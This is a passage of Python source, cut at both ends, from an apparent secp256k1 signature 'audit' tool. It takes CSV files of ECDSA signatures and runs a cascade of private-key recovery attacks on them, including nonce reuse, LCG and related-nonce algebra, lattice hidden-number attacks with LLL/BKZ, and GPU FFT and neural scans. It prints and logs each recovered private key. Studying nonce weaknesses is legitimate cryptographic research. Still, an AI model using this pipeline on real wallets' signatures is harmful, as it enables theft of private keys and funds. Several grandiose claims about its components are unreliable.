        M[m_diff, m_diff] = W_d
        W_t = N_ORDER // 2
        M[m_diff + 1, m_diff + 1] = W_t
        LLL.reduction(M)
        BKZ.reduction(M, BKZ.Param(block_size=24, max_loops=2, float_type="ld"))
        for row in M:
            w = int(row[m_diff + 1])
            if abs(w) == W_t:
                sgn = 1 if w > 0 else -1
                d_delta = sgn * (int(row[m_diff]) // W_d)
                d_cand = (d_approx + d_delta) % N_ORDER
                r0_est, freq = zk_cdiv_consensus(d_cand, sub_t, sub_u, C)
                if freq >= max(20, int(use_n * 0.55)):
                    return d_cand, C, r0_est, freq, use_n
    return None


def append_hit_log(out_path: str, csv_path: str, method: str, details: str) -> None:
    if not out_path:
        return
    ts = time.strftime("%Y-%m-%d %H:%M:%S")
    with open(out_path, "a", encoding="utf-8") as f:
        f.write(f"[{ts}] HIT | file={csv_path} | {method}\n")
        for line in details.strip().splitlines():
            f.write(f"    {line.strip()}\n")
        f.write("\n")
        f.flush()


def run_audit(
    csv_path: str,
    draws_per_c: int = 15000,
    top_k: int = 0,
    min_cons: int = 0,
    z_thresh: float = 4.0,
    extra_c: Optional[List[int]] = None,
    gpu_bin: Optional[str] = None,
    keep_scored: bool = False,
    out_log: str = "",
    use_resnet_v4: bool = False,
    deep_dual: bool = False,
    ultra_xray: bool = False,
    dead_zone: bool = False,
    insane_xray: bool = False,
    lsb_scan: bool = False,
    full_bits: bool = False,
    suspects_log: str = "cdiv_audit_suspects.txt",
    auto_wagner: bool = False,
) -> bool:
    if gpu_bin is None:
        gpu_bin = os.path.join(REPO_ROOT, "build", "cdiv_ransac_lll_gpu")
    if not os.path.isfile(gpu_bin):
        print(f"ERROR: GPU binary not found at {gpu_bin}. Run `make build/cdiv_ransac_lll_gpu` first.")
        return False

    print("================================================================================")
    print(f" Auto C-Divisor Audit: {csv_path}")
    print("================================================================================")

    # Million-Scale Streaming Selector for large files (>= 10 MB, i.e. 50k - 2M+ rows):
    # Scans ALL rows in ~3-8s (<200 MB RAM), selects optimal pools, solves immediately if hit,
    # or exports a curated <=30,000-row working subset for downstream heavy solvers without OOM!
    curated_tmp_csv = None
    work_csv_path = csv_path
    try:
        fsize_mb = os.path.getsize(csv_path) / (1024.0 * 1024.0)
        if fsize_mb >= 10.0:
            import million_scale_selector as mss
            import tempfile
            print(f"[0/3] Large file detected ({fsize_mb:.1f} MB) -> running Million-Scale Streaming Selector...")
            sel_holder: Dict = {}
            ms_hit = mss.solve_million_scale_file(
                csv_path, verify_secp_key, _run_gpu_xray_batch,
                modulus=N_ORDER, curve="secp256k1",
                deep_45bit=(dead_zone or ultra_xray),
                verbose=True, sel_out=sel_holder,
            )
            if ms_hit is not None:
                d_ms, ms_tag, _ = ms_hit
                pk = d_to_pubkey_hex(d_ms)
                det = f"d_key  : 0x{d_ms:064x}\npubkey : {pk}\nMethod : {ms_tag}"
                print(f"\n  >>> [HIT {ms_tag}] SOLVED!")
                print(f"      d_key  : 0x{d_ms:064x}\n      pubkey : {pk}")
                append_hit_log(out_log, csv_path, ms_tag, det)
                return True
            if sel_holder.get("count", 0) > 40_000:
                fd_t, curated_tmp_csv = tempfile.mkstemp(prefix="secp_curated_", suffix=".csv")
                os.close(fd_t)
                n_exp = mss.export_selected_subset_csv(csv_path, sel_holder, curated_tmp_csv, max_total=30_000)
                print(f"[0/3] Curated {n_exp:,} highest-priority signatures out of {sel_holder['count']:,} for deep audit.")
                work_csv_path = curated_tmp_csv
    except Exception as _ms_exc:
        print(f"  [MILLION-SELECTOR WARNING] {_ms_exc}")

    data = load_rsz_file(work_csv_path)
    if curated_tmp_csv and os.path.exists(curated_tmp_csv):
        try:
            os.remove(curated_tmp_csv)
        except OSError:
            pass
    # Deduplicate exact identical (r, s, z) rows while preserving order
    seen_rsz = set()
    keep_idx = []
    for i in range(data["count"]):
        key = (data["r_list"][i], data["s_list"][i], data["z_list"][i])
        if key not in seen_rsz:
            seen_rsz.add(key)
            keep_idx.append(i)
    n_dups = data["count"] - len(keep_idx)
    if n_dups > 0:
        for k in ("r_list", "s_list", "z_list", "t_list", "u_list"):
            data[k] = [data[k][i] for i in keep_idx]
        data["count"] = len(keep_idx)
        # Recompute duplicate-r index pairs on deduplicated rows
        seen_r = {}
        dups_r = []
        for idx_i, rv in enumerate(data["r_list"]):
            if rv in seen_r:
                dups_r.append((seen_r[rv], idx_i))
            else:
                seen_r[rv] = idx_i
        data["duplicates"] = dups_r

    n = data["count"]
    dup_note = f", deduplicated {n_dups} exact duplicate rows" if n_dups > 0 else ""
    print(f"[1/3] Loaded {n} valid unique (r, s, z) signatures (skipped {data['skipped']} header/invalid{dup_note}).")
    if n < 4:
        print("ERROR: Too few signatures (need at least 4).")
        return False

    # Step 1: Instant nonce reuse & H89 GLV-related nonce check
    d_reuse = check_nonce_reuse(data)
    if d_reuse is not None:
        pk = d_to_pubkey_hex(d_reuse)
        det = f"d_key  : 0x{d_reuse:064x}\npubkey : {pk}"
        print(f"  [CRITICAL] NONCE REUSE DETECTED (duplicate r)! Exact private key:")
        print(f"      d_key  : 0x{d_reuse:064x}\n      pubkey : {pk}")
        append_hit_log(out_log, csv_path, "NONCE_REUSE", det)
        return True

    glv_hit = check_glv_related_nonces_h89(data)
    if glv_hit is not None:
        d_glv, g_info = glv_hit
        pk = d_to_pubkey_hex(d_glv)
        det = f"d_key  : 0x{d_glv:064x}\npubkey : {pk}\n{g_info}"
        print(f"\n  >>> [HIT H89 GLV-RELATED NONCES] Exact private key recovered in O(1)!")
        print(f"      d_key  : 0x{d_glv:064x}\n      pubkey : {pk}\n      info   : {g_info}")
        append_hit_log(out_log, csv_path, "H89_GLV_RELATED", det)
        return True

    # Step 1.5: Instant algebraic LCG (k_{i+1} = a*k_i + b) & Linear Step (k_{i+1} = k_i + Delta) check
    t0_lcg = time.perf_counter()
    lcg_hit = check_lcg_and_linear_nonces(data["t_list"], data["u_list"])
    if lcg_hit is not None:
        lcg_kind, d_lcg, lcg_info = lcg_hit
        dt_lcg = time.perf_counter() - t0_lcg
        pk = d_to_pubkey_hex(d_lcg)
        det = f"d_key  : 0x{d_lcg:064x}\npubkey : {pk}\n{lcg_info}"
        print(f"\n  >>> [HIT {lcg_kind}] Exact PRNG relation SOLVED in {dt_lcg:.3f}s!")
        print(f"      d_key  : 0x{d_lcg:064x}")
        print(f"      pubkey : {pk}")
        print(f"      info   : {lcg_info}")
        append_hit_log(out_log, csv_path, lcg_kind, det)
        return True

    # Step 1.6: Ported Cantor-Zassenhaus Algebraic PRNG Suite (18 PRNGs) & Breitner-Heninger Fast LLL/HKZ (4..24 sigs)
    try:
        import secp256k1_advanced_hypotheses as sah

        t0_adv = time.perf_counter()
        prng_hit = sah.check_secp_algebraic_prngs(data, verify_secp_key)
        if prng_hit is not None:
            d_adv, adv_tag = prng_hit
            pk = d_to_pubkey_hex(d_adv)
            det = f"d_key  : 0x{d_adv:064x}\npubkey : {pk}\nMethod : {adv_tag}"
            print(f"\n  >>> [HIT {adv_tag}] SOLVED in {time.perf_counter() - t0_adv:.3f}s!")
            print(f"      d_key  : 0x{d_adv:064x}\n      pubkey : {pk}")
            append_hit_log(out_log, csv_path, adv_tag, det)
            return True

        bh_hit = sah.check_breitner_heninger_fast_lll_secp(data, verify_secp_key)
        if bh_hit is not None:
            d_bh, bh_tag = bh_hit
            pk = d_to_pubkey_hex(d_bh)
            det = f"d_key  : 0x{d_bh:064x}\npubkey : {pk}\nMethod : {bh_tag}"
            print(f"\n  >>> [HIT {bh_tag}] SOLVED in {time.perf_counter() - t0_adv:.3f}s!")
            print(f"      d_key  : 0x{d_bh:064x}\n      pubkey : {pk}")
            append_hit_log(out_log, csv_path, bh_tag, det)
            return True

        # Full-File Small-m LLL RANSAC across ALL n rows (catches 5-15% shuffled >=80b/128b leaks in 20k+ files)
        if n >= 20:
            import lattice_inlier_net as lin
            ff_hit = lin.full_file_small_m_ransac_hnp(
                data["t_list"], data["u_list"], data, verify_secp_key,
                modulus=N_ORDER, max_trials_m3=2500, max_trials_m4=8000,
            )
            if ff_hit is not None:
                d_ff, ff_tag = ff_hit
                pk = d_to_pubkey_hex(d_ff)
                det = f"d_key  : 0x{d_ff:064x}\npubkey : {pk}\nMethod : {ff_tag}"
                print(f"\n  >>> [HIT {ff_tag}] SOLVED in {time.perf_counter() - t0_adv:.3f}s!")
                print(f"      d_key  : 0x{d_ff:064x}\n      pubkey : {pk}")
                append_hit_log(out_log, csv_path, ff_tag, det)
                return True

        # Neural Lattice-Reduced Inlier Scorer: separates useful signatures from 15-30% outliers!
        if 24 <= n <= 240:
            import lattice_inlier_net as lin
            nl_hit = lin.neural_filter_and_solve_hnp(
                data["t_list"], data["u_list"], data, verify_secp_key, sah.bdd_predicate_search_secp,
                modulus=N_ORDER, bits_list=(24, 16), n_subsets=48,
            )
            if nl_hit is not None:
                d_nl, nl_tag, _ = nl_hit
                pk = d_to_pubkey_hex(d_nl)
                det = f"d_key  : 0x{d_nl:064x}\npubkey : {pk}\nMethod : {nl_tag}"
                print(f"\n  >>> [HIT {nl_tag}] SOLVED in {time.perf_counter() - t0_adv:.3f}s!")
                print(f"      d_key  : 0x{d_nl:064x}\n      pubkey : {pk}")
                append_hit_log(out_log, csv_path, nl_tag, det)
                return True
    except Exception:
        pass

    # Step 2: Check if CSV already has scores; if clean, run Toroidal circular scan
    has_scores = detect_existing_scores(csv_path)
    target_csv = csv_path
    tmp_scored_path = None

    if has_scores:
        print("[2/3] CSV already contains 4th `score` column -> using GPU WEIGHTED-RANSAC directly.")
    elif use_resnet_v4 and n >= 200:
        v4_bin = os.path.join(REPO_ROOT, "build", "toroidal_resnet_v4")
        if os.path.isfile(v4_bin):
            tmp_scored_path = csv_path + ".toroid_scored.csv"
            t0 = time.perf_counter()
            proc = subprocess.run(
                [v4_bin, csv_path, str(n), "--real-only", "--score-csv", tmp_scored_path],
                capture_output=True, text=True,
            )
            dt_t = time.perf_counter() - t0
            v4_val, v4_z = 50.0, 0.0
            for ln in proc.stdout.splitlines():
                if ln.startswith("V4_SUMMARY"):
                    for tok in ln.split():
                        if tok.startswith("VAL="):
                            v4_val = float(tok.split("=")[1])
                        elif tok.startswith("Z="):
                            v4_z = float(tok.split("=")[1])
            if v4_z > z_thresh and os.path.isfile(tmp_scored_path):
                target_csv = tmp_scored_path
                print(f"[2/3] Toroidal ResNet v4.0 GPU ({dt_t:.2f}s): ANOMALY DETECTED! VAL={v4_val:.2f}%, Z={v4_z:+.2f}σ.")
                print(f"      Using ResNet v4.0 neural scores -> GPU WEIGHTED-RANSAC.")
            else:
                print(f"[2/3] Toroidal ResNet v4.0 GPU ({dt_t:.2f}s): clean (VAL={v4_val:.2f}%, Z={v4_z:+.2f}σ <= {z_thresh:.1f}σ) -> checking analytical Rayleigh scan...")
                if os.path.exists(tmp_scored_path) and not keep_scored:
                    os.remove(tmp_scored_path)
                    tmp_scored_path = None
        else:
            print(f"[2/3] WARNING: {v4_bin} not found, falling back to fast Rayleigh scan.")

    if not has_scores and target_csv == csv_path:
        t0 = time.perf_counter()
        best_z, best_ch, scores = toroidal_scan_and_score(data["r_list"], data["s_list"], z_thresh=z_thresh)
        dt_t = time.perf_counter() - t0
        if scores is not None:
            tmp_scored_path = csv_path + ".toroid_scored.csv"
            write_scored_csv(tmp_scored_path, data["r_list"], data["s_list"], data["z_list"], scores)
            target_csv = tmp_scored_path
            print(f"[2/3] Toroidal scan ({dt_t:.3f}s): ANOMALY DETECTED! max Z = {best_z:.2f}σ on `{best_ch}`.")
            print(f"      Exported weighted CSV -> {tmp_scored_path} (enabling GPU WEIGHTED-RANSAC).")
        else:
            print(f"[2/3] Toroidal scan ({dt_t:.3f}s): clean (max Z = {best_z:.2f}σ <= {z_thresh:.1f}σ on `{best_ch}`).")
            print(f"      No observable toroidal bias in (r, s, z) -> using blind GPU UNIFORM-RANSAC.")

    # Step 2.5: Fast blind H45 (adjacent diff-divisible pairs) & H41 (Near-C-Divisor with 16b jitter)
    fams = build_smooth_families()
    t0_h = time.perf_counter()
    h45 = check_diff_divisible_pairs_h45(data["t_list"], data["u_list"], fams)
    if h45 is not None:
        h_name, h_D, d_rec, m_pairs, tot_pairs = h45
        dt_h = time.perf_counter() - t0_h
        det = (
            f"d_key     : 0x{d_rec:064x}\n"
            f"pubkey    : {d_to_pubkey_hex(d_rec)}\n"
            f"Divisor D : {h_name} ({h_D})\n"
            f"Consensus : {m_pairs} / {tot_pairs} adjacent pairs satisfied D | (k_b - k_a)"
        )
        print(f"\n  >>> [HIT H45 DIFF-PAIRS] {h_name} SOLVED in {dt_h:.3f}s!")
        for ln in det.splitlines():
            print("     ", ln)
        append_hit_log(out_log, csv_path, f"H45_DIFF_PAIRS {h_name}", det)
        return True

    h41 = check_near_c_divisor_h41(data["t_list"], data["u_list"], fams, noise_bits=16)
    if h41 is not None:
        h_name, h_D, d_rec, m_in, tot_s = h41
        dt_h = time.perf_counter() - t0_h
        det = (
            f"d_key     : 0x{d_rec:064x}\n"
            f"pubkey    : {d_to_pubkey_hex(d_rec)}\n"
            f"Divisor D : {h_name} ({h_D}, noise <= 16b)\n"
            f"Consensus : {m_in} / {tot_s} sigs matched Near-C-Divisor (|eps| < 2^16)"
        )
        print(f"\n  >>> [HIT H41 NEAR-C-DIVISOR] {h_name} (<=16b jitter) SOLVED in {dt_h:.3f}s!")
        for ln in det.splitlines():
            print("     ", ln)
        append_hit_log(out_log, csv_path, f"H41_NEAR_CDIV {h_name}", det)
        return True
    print(f"[2.5] H45 (diff-pairs) & H41 (Near-C-Divisor <=16b jitter): clean ({time.perf_counter() - t0_h:.3f}s).")

    # Step 2.6: Interdisciplinary Geometric/Topological/Chaos Scan (~0.07s: Optimal Transport + Takens RQA + TDA T^2)
    try:
        import toroidal_topo_chaos as ttc
        geo = ttc.run_interdisciplinary_scan(data["r_list"], data["s_list"], data["t_list"], data["u_list"])
        if geo["anomaly"]:
            flags_g = []
            if geo["ot"]["anomaly"]:
                flags_g.append(f"OT({geo['ot']['best_channel']},Z={geo['ot']['max_z']:.2f},W1={geo['ot']['best_w1']:.4f})")
            if geo["rqa"]["anomaly"]:
                flags_g.append(f"CHAOS_RQA(DET={geo['rqa']['det']:.3f},Z={geo['rqa']['z_rqa']:.2f},D2={geo['rqa']['d2']:.2f})")
            if geo["tda"]["anomaly"]:
                flags_g.append(f"TDA({geo['tda']['best_plane']},Z={geo['tda']['max_z']:.2f})")
            print(f"[2.6] Geo/Topo/Chaos ALERT ({geo['elapsed_s']*1000:.1f}ms): " + " | ".join(flags_g))
            if suspects_log:
                append_hit_log(suspects_log, csv_path, "GEO_TOPO_CHAOS_ANOMALY", " | ".join(flags_g))
        else:
            print(f"[2.6] Geo/Topo/Chaos (OT+RQA+TDA): clean ({geo['elapsed_s']*1000:.1f}ms | "
                  f"OT={geo['ot']['max_z']:.2f}σ, RQA={geo['rqa']['z_rqa']:.2f}σ/D2={geo['rqa']['d2']:.2f}, TDA={geo['tda']['max_z']:.2f}σ).")
    except Exception:
        pass

    # Step 2.65: Info-Theory / NIST / Dynamical RNG Audit (X70-X79, Y62, Y67; BIP-62 low-S aware)
    try:
        import secp256k1_advanced_hypotheses as sah
        info_res = sah.check_secp_info_and_spectral_audit(data)
        if info_res["anomaly"]:
            flags_str = " | ".join(info_res["flags"])
            print(f"[2.65] SECP256K1 INFO-THEORY ALERT: {flags_str}")
            if suspects_log:
                append_hit_log(suspects_log, csv_path, "SECP_INFO_THEORY_ANOMALY", flags_str)
    except Exception:
        pass

    # Step 2.68: Unsupervised 20D Structural Window Clustering & Regime-Shift Assistant (n >= 256)
    if n >= 256:
        try:
            import structure_assistant as sa
            sa_w = sa.analyze_intra_file_windows(data, window_size=128, step_size=128)
            if sa_w["n_anomalies"] > 0:
                top_w = max(sa_w["items"], key=lambda z: z["anomaly_score"])
                sa_msg = (
                    f"anomalous_windows={sa_w['n_anomalies']}/{len(sa_w['items'])}, "
                    f"shifts={len(sa_w.get('regime_shifts', []))}, "
                    f"top={top_w['label']} (score={top_w['anomaly_score']:.2f}: {', '.join(top_w['top_drivers'])})"
                )
                print(f"[2.68] STRUCTURE ASSISTANT ALERT: {sa_msg}")
                if suspects_log:
                    append_hit_log(suspects_log, csv_path, "SECP_STRUCTURE_WINDOW_ANOMALY", sa_msg)
        except Exception:
            pass

    # Step 2.75 (optional --deep-dual / --ultra-xray / --dead-zone / --insane-xray / --lsb / --full-bits):
    # Native C++ POSIX fork-pool BKZ + GPU 2^23 cuFFT X-Ray + HARPS CCF + DEEP_MF + CLEAN + Horne!
    if (deep_dual or ultra_xray or dead_zone or insane_xray or lsb_scan or full_bits) and n >= 60:
        br = fast_gpu_dual_xray(
            data["t_list"],
            data["u_list"],
            z_list=data["z_list"],
            ultra_xray=ultra_xray,
            dead_zone=dead_zone,
            insane_xray=insane_xray,
            lsb_scan=lsb_scan,
            full_bits=full_bits,
        )
        bh_k, bh_snr = br["best_h"]
        bd_name, bd_snr = br["best_div"]
        ext_info = f", ext={br['ext_mode']}({br['ext_snr']:.2f})" if br.get("ext_mode") else ""
        dmf_info = f", dmf={br['dmf_snr']:.2f}" if br.get("dmf_snr", 0.0) > 0.0 else ""
        ccf_info = f", ccf_d={br.get('ccf_deep_snr', 0.0):.2f}, ccf_e={br.get('ccf_even_snr', 0.0):.2f}" if br.get("ccf_deep_snr", 0.0) > 0.0 else ""
        horne_info = f", horne={br['horne_snr']:.2f}" if br.get("horne_snr", 0.0) > 0.0 else ""
        bstack_info = f", bit256={br['bit_stack_snr']:.2f}" if br.get("bit_stack_snr", 0.0) > 0.0 else ""
        clean_info = f", clean2={br['clean_res_snr']:.2f}" if br.get("clean_res_snr", 0.0) > 0.0 else ""
        print(f"[2.75] GPU Dual-Lattice X-Ray ({br['elapsed_s']:.2f}s, {br['n_pairs']} pairs): "
              f"verdict={br['verdict']} | h1={br['snr_h1']:.2f}, hs={br['hs_snr']:.2f}{dmf_info}{ccf_info}{horne_info}{bstack_info}{clean_info}, "
              f"best_h=h{bh_k}({bh_snr:.2f}), best_C={bd_name}({bd_snr:.2f}){ext_info}")
        if br.get("omp_peaks"):
            for pk_id, pk_snr, pk_d in br["omp_peaks"]:
                print(f"  >>> [COMPRESSED SENSING OMP PEAK #{pk_id}] Residual SNR={pk_snr:.2f} "
                      f"(mixed key/mode #{pk_id}: d_approx=0x{pk_d:064x})")
        elif br.get("clean_res_snr", 0.0) >= 5.4:
            print(f"  >>> [HOGBOM CLEAN 2ND-SIGNAL ALERT] Residual peak SNR={br['clean_res_snr']:.2f} "
                  f"(possible mixed 2nd key / multi-leak: d2_approx=0x{br['clean_d2_approx']:064x})")
        if br.get("suspect") and suspects_log:
            susp_det = (
                f"n_sigs={n} | h1={br['snr_h1']:.2f}, hs={br['hs_snr']:.2f}, dmf={br.get('dmf_snr', 0.0):.2f} "
                f"(grey zone: recommend --insane-xray or Echelon-3 G6K/Wagner)"
            )
            print(f"  >>> [GREY-ZONE SUSPECT] Logged to {suspects_log}: {susp_det}")
            append_hit_log(suspects_log, csv_path, "GREY_ZONE_SUSPECT", susp_det)
        # 1D-CNN Multi-Harmonic Spectral Pattern Detector (Top-4 Multi-Peak!) + Prefix Peeling on CLEAN/grey-zone spectra
        if br["verdict"] == "CLEAN" and (br.get("cand_patches") or br.get("spec_patches")):
            try:
                import spectral_cnn as scnn
                cnn = scnn.get_pretrained_spectral_cnn()
                c_patches = br.get("cand_patches") or {0: br["spec_patches"]}
                c_bins = br.get("cand_bins") or {0: (int(round(br.get("sub_bin", 0.0))), br["snr_h1"])}
                for cid in sorted(c_patches.keys()):
                    c_bin, c_snr = c_bins.get(cid, (int(round(br.get("sub_bin", 0.0))), br["snr_h1"]))
                    h_s_c = dict(br.get("h_snrs", {}))
                    h_s_c[1] = c_snr
                    cnn_p = cnn.predict(
                        c_patches[cid], h_s_c,
                        br.get("dmf_snr", 0.0), br.get("ccf_deep_snr", 0.0), br.get("ccf_even_snr", 0.0),
                        prob_thresh=0.90,
                    )
                    if cnn_p["signal"]:
                        d_cand0 = int(round((float(c_bin) / float(1 << 23)) * float(N_ORDER))) % N_ORDER
                        print(
                            f"  >>> [1D-CNN TOP-{cid+1} SPECTRAL PATTERN] class={cnn_p['pred_class']} P(sig)={cnn_p['p_signal']:.3f} "
                            f"(cand#{cid} snr={c_snr:.2f}) -> verifying via Prefix Peeling + BKZ!"
                        )
                        d_peel, kb_peel = iterative_xray_peel_bits(data["t_list"], data["u_list"], d_cand0, n_extra_passes=1)
                        cnn_res = auto_solve_msb_leak(data["t_list"], data["u_list"], d_approx=d_peel)
                        if cnn_res is not None and verify_secp_key(cnn_res[0], data, 4):
                            d_cn = cnn_res[0]
                            det_cn = f"d_key  : 0x{d_cn:064x}\npubkey : {d_to_pubkey_hex(d_cn)}\nMethod : 1D_CNN_TOP{cid+1}_{cnn_p['pred_class']}_PEEL_{kb_peel}b"
                            print(f"\n  >>> [HIT 1D-CNN TOP-{cid+1} + PREFIX PEELING] SOLVED!\n      d_key  : 0x{d_cn:064x}")
                            append_hit_log(out_log, csv_path, f"1D_CNN_TOP{cid+1}_{cnn_p['pred_class']}", det_cn)
                            return True
                        if suspects_log:
                            append_hit_log(
                                suspects_log, csv_path, f"1D_CNN_TOP{cid+1}_{cnn_p['pred_class']}",
                                f"P(sig)={cnn_p['p_signal']:.3f}, cand_snr={c_snr:.2f}, d_prefix=0x{d_peel:064x}",
                            )
                        break
            except Exception:
                pass
        # X63 Even/Odd Split-Half Spectral Cross-Coherence confirmation on grey-zone suspects
        if br.get("suspect") and br["verdict"] == "CLEAN" and n >= 130:
            try:
                import secp256k1_advanced_hypotheses as sah
                x63 = sah.check_x63_even_odd_coherence_secp(data["t_list"], data["u_list"], _run_gpu_xray_batch)
                if x63["coherent"]:
                    print(f"  >>> [X63 EVEN/ODD COHERENT] even={x63['even_snr']:.2f}, odd={x63['odd_snr']:.2f}, bin_diff={x63['bin_diff']:.1f} -> launching solver!")
                    x63_res = auto_solve_msb_leak(data["t_list"], data["u_list"], d_approx=x63["d_approx"])
                    if x63_res is not None and verify_secp_key(x63_res[0], data, 4):
                        d_x63 = x63_res[0]
                        det_x63 = f"d_key  : 0x{d_x63:064x}\npubkey : {d_to_pubkey_hex(d_x63)}\nMethod : X63_EVEN_ODD_COHERENCE"
                        print(f"\n  >>> [HIT X63 EVEN/ODD COHERENCE] SOLVED!\n      d_key  : 0x{d_x63:064x}")
                        append_hit_log(out_log, csv_path, "X63_EVEN_ODD_COHERENCE", det_x63)
                        return True
            except Exception:
                pass
        # 3-Pass Iterative Neural Pruning ("Centrifuge") -> GPU 2^23 cuFFT + 1D-CNN (dual-scale 20b & 16b!)
        if br["verdict"] == "CLEAN" and n >= 140:
            try:
                import lattice_inlier_net as lin
                for est_b in (20, 16):
                    pr3 = lin.iterative_neural_prune_and_fft_xray(
                        data["t_list"], data["u_list"], _run_gpu_xray_batch, modulus=N_ORDER, est_bits=est_b
                    )
                    if pr3["found"]:
                        print(
                            f"  >>> [3-PASS NEURAL PRUNING ({est_b}b) -> FFT HIT!] {pr3['cnn_class']} SNR={pr3['snr']:.2f} "
                            f"quals={pr3['pass_quals']} ({pr3['elapsed_s']:.2f}s) -> launching solver on pruned pool!"
                        )
                        ci = pr3["clean_indices"]
                        pr_res = auto_solve_msb_leak([data["t_list"][i] for i in ci], [data["u_list"][i] for i in ci], d_approx=pr3["d_approx"])
                        if pr_res is not None and verify_secp_key(pr_res[0], data, 4):
                            d_pr = pr_res[0]
                            det_pr = f"d_key  : 0x{d_pr:064x}\npubkey : {d_to_pubkey_hex(d_pr)}\nMethod : 3PASS_NEURAL_PRUNE_{est_b}b_FFT_{pr3['cnn_class']}"
                            print(f"\n  >>> [HIT 3-PASS NEURAL PRUNING + FFT] SOLVED!\n      d_key  : 0x{d_pr:064x}")
                            append_hit_log(out_log, csv_path, f"3PASS_NEURAL_PRUNE_{est_b}b_{pr3['cnn_class']}", det_pr)
                            return True
                        if suspects_log:
                            append_hit_log(
                                suspects_log, csv_path, f"3PASS_NEURAL_PRUNE_{est_b}b_{pr3['cnn_class']}",
                                f"SNR={pr3['snr']:.2f}, quals={pr3['pass_quals']}, d_approx=0x{pr3['d_approx']:064x}",
                            )
                        break

                # Fast Neural C-Divisor Sieve + 3-Pass Centrifuge (eliminates wrong divisors & solves 20% outlier C-divisors!)
                cd_hit = lin.sieve_and_prune_cdivisors_hnp(
                    data["t_list"], data["u_list"], data, verify_secp_key, sah.bdd_predicate_search_secp,
                    xray_batch_fn=_run_gpu_xray_batch, modulus=N_ORDER,
                    divisors=list(extra_c or []) + lin.DEFAULT_SIEVE_DIVISORS,
                )
                if cd_hit is not None:
                    d_cd, c_cd, r0_cd, cd_tag = cd_hit
                    det_cd = f"d_key  : 0x{d_cd:064x}\npubkey : {d_to_pubkey_hex(d_cd)}\nDivisor: C={c_cd}, r0={r0_cd}\nMethod : {cd_tag}"
                    print(f"\n  >>> [HIT {cd_tag}] SOLVED!\n      d_key  : 0x{d_cd:064x}\n      C={c_cd}, r0={r0_cd}")
                    append_hit_log(out_log, csv_path, cd_tag, det_cd)
                    return True
            except Exception:
                pass
        # X64 Cross-Window Coherent Bin-Stacking (RAW + Intra-Window DIFF across K=4..6 windows)
        if br["verdict"] == "CLEAN" and n >= 320:
            try:
                import secp256k1_advanced_hypotheses as sah
                cw = sah.check_cross_window_bin_stacking_secp(data["t_list"], data["u_list"], _run_gpu_xray_batch)
                if cw["coherent"]:
                    print(
                        f"  >>> [X64 CROSS-WINDOW COHERENT HIT!] mode={cw['mode']} | {cw['agree_count']}/{cw['n_windows']} windows agreed "
                        f"| mean_SNR={cw['mean_snr']:.2f} | combined={cw['combined_snr']:.2f} -> launching solver!"
                    )
                    if cw["mode"] == "DIFF":
                        dt_all = [(data["t_list"][i + 1] - data["t_list"][i]) % N_ORDER for i in range(n - 1)]
                        du_all = [(data["u_list"][i + 1] - data["u_list"][i]) % N_ORDER for i in range(n - 1)]
                        cw_res = auto_solve_msb_leak(dt_all, du_all, d_approx=cw["d_approx"])
                    else:
                        cw_res = auto_solve_msb_leak(data["t_list"], data["u_list"], d_approx=cw["d_approx"])
                    if cw_res is not None and verify_secp_key(cw_res[0], data, 4):
                        d_cw = cw_res[0]
                        det_cw = f"d_key  : 0x{d_cw:064x}\npubkey : {d_to_pubkey_hex(d_cw)}\nMethod : X64_CROSS_WINDOW_{cw['mode']}"
                        print(f"\n  >>> [HIT X64 CROSS-WINDOW {cw['mode']}] SOLVED!\n      d_key  : 0x{d_cw:064x}")
                        append_hit_log(out_log, csv_path, f"X64_CROSS_WINDOW_{cw['mode']}", det_cw)
                        return True
                    if suspects_log:
                        append_hit_log(
                            suspects_log, csv_path, f"X64_CROSS_WINDOW_{cw['mode']}",
                            f"agree={cw['agree_count']}/{cw['n_windows']}, mean_snr={cw['mean_snr']:.2f}, d_approx=0x{cw['d_approx']:064x}",
                        )
            except Exception:
                pass
        # N43/N44 Local RNG Burst & Changepoint Scanner on CLEAN files with >= 220 sigs
        if br["verdict"] == "CLEAN" and n >= 220:
            try:
                import secp256k1_advanced_hypotheses as sah
                burst = sah.scan_local_burst_and_changepoint_secp(data["t_list"], data["u_list"], _run_gpu_xray_batch)
                if burst["burst_found"]:
                    bw0, bw1 = burst["best_window"]
                    print(f"  >>> [N43/N44 LOCAL BURST] window=[{bw0}:{bw1}] SNR={burst['best_snr']:.2f}, Haar={burst['max_haar_contrast']:.2f} -> launching solver!")
                    b_res = auto_solve_msb_leak(data["t_list"][bw0:bw1], data["u_list"][bw0:bw1], d_approx=burst["d_approx"])
                    if b_res is not None and verify_secp_key(b_res[0], data, 4):
                        d_b = b_res[0]
                        det_b = f"d_key  : 0x{d_b:064x}\npubkey : {d_to_pubkey_hex(d_b)}\nMethod : N43_LOCAL_BURST[{bw0}:{bw1}]"
                        print(f"\n  >>> [HIT N43/N44 LOCAL BURST] SOLVED!\n      d_key  : 0x{d_b:064x}")
                        append_hit_log(out_log, csv_path, f"N43_LOCAL_BURST_{bw0}_{bw1}", det_b)
                        return True
            except Exception:
                pass
        if br["verdict"] == "CLEAN" and n >= 50000:
            w_bin = os.path.join(REPO_ROOT, "build", "streaming_wagner_500k_v4")
            print(f"  >>> [ECHELON-3 ADVISORY] Large dataset ({n} sigs) clean on fast X-Ray -> "
                  f"eligible for 3.0-bit Wagner 8-sum + FP16 cuFFT (`{w_bin}`).")
            if auto_wagner and os.path.isfile(w_bin):
                print(f"  >>> [--auto-wagner] Binary ready at {w_bin} (run standalone for 5-12 min 3.0-bit scan).")
        if br["verdict"] != "CLEAN":
            det = (
                f"verdict={br['verdict']} | recommended_engine={br['engine']}\n"
                f"snr_h1={br['snr_h1']:.2f}, best_h=h{bh_k}({bh_snr:.2f}), best_C={bd_name}({bd_snr:.2f}){ext_info}"
            )
            print(f"  >>> [GPU DUAL X-RAY ALERT] {br['verdict']} -> launching closed-loop solver...")
            w0, w1 = br["win_slice"]
            sl_t, sl_u = data["t_list"][w0:w1], data["u_list"][w0:w1]
            if br["verdict"].startswith("EXT_"):
                t0_ex = time.perf_counter()
                em = br["ext_mode"]
                if em.startswith("MIDBIT_SHIFT"):
                    sh = int(em.replace("MIDBIT_SHIFT", ""))
                    mul_s = 1 << sh
                    et = [(t * mul_s) % N_ORDER for t in sl_t]
                    eu = [(u * mul_s) % N_ORDER for u in sl_u]
                elif em == "DRIFT_LAG1":
                    et = [(sl_t[i + 1] - sl_t[i]) % N_ORDER for i in range(len(sl_t) - 1)]
                    eu = [(sl_u[i + 1] - sl_u[i]) % N_ORDER for i in range(len(sl_u) - 1)]
                elif em == "DIFF2_NOISY_STEP":
